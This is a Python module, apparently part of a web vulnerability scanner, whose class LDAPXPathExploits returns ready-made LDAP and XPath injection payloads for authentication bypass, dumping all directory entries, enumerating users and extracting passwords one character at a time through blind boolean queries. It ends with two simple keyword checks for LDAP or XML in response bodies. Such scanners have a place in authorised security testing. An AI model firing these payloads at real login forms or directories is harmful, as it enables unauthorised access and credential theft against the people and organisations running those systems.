import re
from typing import Dict, List, Any


class LDAPXPathExploits:
    """LDAP Injection and XPath Injection exploits."""

    def generate_ldap_payloads(self) -> List[Dict]:
        return [
            {'name': 'LDAP Auth Bypass', 'payload': '*)(objectClass=*', 'detection': 'bypass authentication', 'severity': 'CRITICAL', 'type': 'ldap'},
            {'name': 'LDAP OR Injection', 'payload': '*)|(objectClass=*', 'detection': 'return all entries', 'severity': 'CRITICAL', 'type': 'ldap'},
            {'name': 'LDAP Wildcard', 'payload': 'admin*)(uid=*))(|(uid=*', 'detection': 'enumerate users', 'severity': 'HIGH', 'type': 'ldap'},
            {'name': 'LDAP Boolean True', 'payload': '*)(&(objectClass=*)', 'detection': 'always true condition', 'severity': 'HIGH', 'type': 'ldap'},
            {'name': 'LDAP Boolean False', 'payload': '*)(&(objectClass=invalid)', 'detection': 'always false condition', 'severity': 'MEDIUM', 'type': 'ldap'},
            {'name': 'LDAP Blind', 'payload': 'admin*)(uid=admin*', 'detection': 'different responses for true/false', 'severity': 'HIGH', 'type': 'ldap'},
        ]

    def generate_xpath_payloads(self) -> List[Dict]:
        return [
            {'name': 'XPath Auth Bypass', 'payload': "' or '1'='1", 'detection': 'bypass authentication', 'severity': 'CRITICAL', 'type': 'xpath'},
            {'name': 'XPath Extract All', 'payload': "' or 1=1] | //user/*", 'detection': 'all user data returned', 'severity': 'CRITICAL', 'type': 'xpath'},
            {'name': 'XPath Count', 'payload': "' and count(//user)=5 and '1'='1", 'detection': 'enumerate user count', 'severity': 'HIGH', 'type': 'xpath'},
            {'name': 'XPath String Length', 'payload': "' and string-length(//user[1]/password)=8 and '1'='1", 'detection': 'determine password length', 'severity': 'HIGH', 'type': 'xpath'},
            {'name': 'XPath Substring', 'payload': "' and substring(//user[1]/password,1,1)='a' and '1'='1", 'detection': 'extract password character by character', 'severity': 'CRITICAL', 'type': 'xpath'},
            {'name': 'XPath Blind Boolean', 'payload': "' and //user[1]/role='admin' and '1'='1", 'detection': 'different responses', 'severity': 'HIGH', 'type': 'xpath'},
        ]

    def detect_ldap_indicators(self, body: str) -> List[Dict]:
        findings = []
        if 'ldap' in body.lower() or 'active directory' in body.lower():
            findings.append({'type': 'ldap_detected', 'severity': 'MEDIUM', 'detail': 'LDAP/Active Directory detected', 'confidence': 0.6})
        return findings

    def detect_xpath_indicators(self, body: str) -> List[Dict]:
        findings = []
        if 'xpath' in body.lower() or 'xml' in body.lower()[:500]:
            findings.append({'type': 'xpath_detected', 'severity': 'MEDIUM', 'detail': 'XML/XPath usage detected', 'confidence': 0.5})
        return findings
